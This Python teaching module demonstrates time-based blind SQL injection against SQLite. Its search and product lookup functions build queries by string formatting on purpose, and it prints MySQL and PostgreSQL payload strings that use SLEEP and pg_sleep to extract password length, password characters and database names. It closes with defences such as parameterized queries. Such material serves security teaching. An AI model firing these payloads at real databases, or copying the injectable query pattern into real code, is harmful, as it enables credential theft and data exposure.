"""
Time-Based SQL Injection Examples
Demonstrates time-based blind SQL injection vulnerabilities.

⚠️ WARNING: VULNERABLE CODE - FOR EDUCATIONAL PURPOSES ONLY ⚠️
"""

import sqlite3
import time
from pathlib import Path


class TimeBasedSQLInjection:
    """
    Demonstrates time-based blind SQL injection vulnerability.

    VULNERABILITY: Time-based blind SQL injection
    ATTACK VECTOR: Information extraction through response time differences
    """

    def __init__(self, db_path=None):
        if db_path is None:
            db_path = Path(__file__).parent.parent.parent / "data" / "sample.db"
        self.db_path = str(db_path)

    def search_user(self, username):
        """
        VULNERABLE: Searches user with time-based SQL injection vulnerability.

        Example exploit (SQLite doesn't have SLEEP, but we can simulate delay):
            username = "admin' AND CASE WHEN (1=1) THEN (SELECT COUNT(*) FROM users, users AS t1, users AS t2) ELSE 0 END AND '1'='1"

        Note: SQLite doesn't have SLEEP() function like MySQL.
        In real-world scenarios with MySQL/PostgreSQL, you'd use:
            MySQL: "admin' AND IF(1=1, SLEEP(5), 0) AND '1'='1"
            PostgreSQL: "admin' AND CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END AND '1'='1"
        """
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()

        # VULNERABLE: Time-based injection
        query = f"SELECT * FROM users WHERE username = '{username}'"

        print(f"[VULNERABLE] Executing query: {query}")

        start_time = time.time()
        try:
            cursor.execute(query)
            result = cursor.fetchone()
            conn.close()
            elapsed = time.time() - start_time

            return {
                'found': result is not None,
                'elapsed_time': elapsed,
                'result': result
            }
        except sqlite3.Error as e:
            conn.close()
            elapsed = time.time() - start_time
            return {
                'found': False,
                'elapsed_time': elapsed,
                'error': str(e)
            }

    def get_product_info(self, product_id):
        """
        VULNERABLE: Gets product info with time-based SQL injection.

        Example exploit:
            For MySQL: "1 OR IF(LENGTH(database())>5, SLEEP(3), 0)"
            For PostgreSQL: "1 OR CASE WHEN LENGTH(current_database())>5 THEN pg_sleep(3) ELSE 0 END"
        """
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()

        # VULNERABLE: Numeric time-based injection
        query = f"SELECT * FROM products WHERE id = {product_id}"

        print(f"[VULNERABLE] Executing query: {query}")

        start_time = time.time()
        try:
            cursor.execute(query)
            result = cursor.fetchone()
            conn.close()
            elapsed = time.time() - start_time

            return {
                'found': result is not None,
                'elapsed_time': elapsed,
                'result': result
            }
        except sqlite3.Error as e:
            conn.close()
            elapsed = time.time() - start_time
            return {
                'found': False,
                'elapsed_time': elapsed,
                'error': str(e)
            }


class TimeBasedAttackSimulator:
    """
    Simulates time-based SQL injection attacks.
    This demonstrates the concept even though SQLite doesn't have SLEEP.
    """

    def __init__(self):
        self.time_based = TimeBasedSQLInjection()

    def simulate_mysql_time_based_attack(self):
        """
        Simulates a time-based attack that would work on MySQL.
        Note: These payloads won't actually delay in SQLite.
        """
        print("\n[SIMULATION] MySQL Time-Based Attack Payloads")
        print("-" * 70)

        payloads = [
            {
                'name': 'Basic Sleep Test',
                'payload': "admin' AND SLEEP(5) AND '1'='1",
                'description': 'Tests if injection works with 5-second delay'
            },
            {
                'name': 'Conditional Sleep',
                'payload': "admin' AND IF(1=1, SLEEP(5), 0) AND '1'='1",
                'description': 'Delays only if condition is true'
            },
            {
                'name': 'Password Length Check',
                'payload': "admin' AND IF(LENGTH(password)>5, SLEEP(3), 0) AND '1'='1",
                'description': 'Delays if admin password length > 5'
            },
            {
                'name': 'Database Name Length',
                'payload': "admin' AND IF(LENGTH(database())>5, SLEEP(3), 0) AND '1'='1",
                'description': 'Extracts database name length'
            },
            {
                'name': 'Character Extraction',
                'payload': "admin' AND IF(SUBSTR(password,1,1)='a', SLEEP(3), 0) AND '1'='1",
                'description': 'Checks first character of password'
            }
        ]

        for payload_info in payloads:
            print(f"\n  Payload: {payload_info['name']}")
            print(f"  Description: {payload_info['description']}")
            print(f"  Query: {payload_info['payload']}")
            print(f"  Note: Would cause delay in MySQL if condition is true")

    def simulate_postgresql_time_based_attack(self):
        """
        Simulates a time-based attack that would work on PostgreSQL.
        """
        print("\n[SIMULATION] PostgreSQL Time-Based Attack Payloads")
        print("-" * 70)

        payloads = [
            {
                'name': 'Basic Sleep Test',
                'payload': "admin' AND (SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END) IS NOT NULL AND '1'='1",
                'description': 'Tests if injection works with 5-second delay'
            },
            {
                'name': 'Database Version Check',
                'payload': "admin' AND (SELECT CASE WHEN (CAST(current_setting('server_version_num') AS INTEGER)>90000) THEN pg_sleep(3) END) IS NOT NULL AND '1'='1",
                'description': 'Delays if PostgreSQL version > 9.0'
            },
            {
                'name': 'Password Length Extraction',
                'payload': "admin' AND (SELECT CASE WHEN (LENGTH(password)>5) THEN pg_sleep(3) END FROM users WHERE username='admin') IS NOT NULL AND '1'='1",
                'description': 'Delays if admin password length > 5'
            }
        ]

        for payload_info in payloads:
            print(f"\n  Payload: {payload_info['name']}")
            print(f"  Description: {payload_info['description']}")
            print(f"  Query: {payload_info['payload']}")
            print(f"  Note: Would cause delay in PostgreSQL if condition is true")

    def demonstrate_time_differences(self):
        """
        Demonstrates how attackers use time differences to extract data.
        """
        print("\n[DEMONSTRATION] Time-Based Information Extraction")
        print("-" * 70)

        print("\n  Concept: Attackers measure response times to infer boolean conditions")
        print("\n  Example attack flow:")
        print("    1. Normal query: ~0.01s response time")
        print("    2. Query with FALSE condition: ~0.01s response time")
        print("    3. Query with TRUE condition + SLEEP(5): ~5.01s response time")
        print("\n  By observing time differences, attackers can extract data bit by bit.")

        # Demonstrate with actual queries (no delay in SQLite, but shows concept)
        print("\n  Testing with SQLite (no actual delays):")

        result1 = self.time_based.search_user("admin")
        print(f"\n  Normal query time: {result1['elapsed_time']:.4f}s")

        result2 = self.time_based.search_user("admin' AND '1'='1")
        print(f"  Query with TRUE condition: {result2['elapsed_time']:.4f}s")

        result3 = self.time_based.search_user("admin' AND '1'='2")
        print(f"  Query with FALSE condition: {result3['elapsed_time']:.4f}s")


def demonstrate_time_based_sqli():
    """Demonstrates time-based SQL injection concepts."""
    print("\n" + "="*70)
    print("TIME-BASED SQL INJECTION DEMONSTRATION")
    print("="*70)

    print("\nNOTE: SQLite doesn't support SLEEP() function.")
    print("These examples show payloads that work on MySQL/PostgreSQL.")
    print("="*70)

    simulator = TimeBasedAttackSimulator()

    # Show MySQL payloads
    simulator.simulate_mysql_time_based_attack()

    # Show PostgreSQL payloads
    simulator.simulate_postgresql_time_based_attack()

    # Demonstrate the concept
    simulator.demonstrate_time_differences()

    # Educational content
    print("\n[EDUCATIONAL] Why Time-Based Injection is Powerful")
    print("-" * 70)
    print("""
  1. Works when no output is returned (completely blind)
  2. Can extract any data from the database
  3. Bypasses most output filtering
  4. Works even with error suppression
  5. Can be automated with tools like sqlmap

  Defense strategies:
  - Use parameterized queries (prevents injection entirely)
  - Implement query timeouts
  - Monitor and alert on slow queries
  - Use database firewalls (WAF)
  - Principle of least privilege for database users
    """)

    print("\n" + "="*70)


if __name__ == "__main__":
    demonstrate_time_based_sqli()
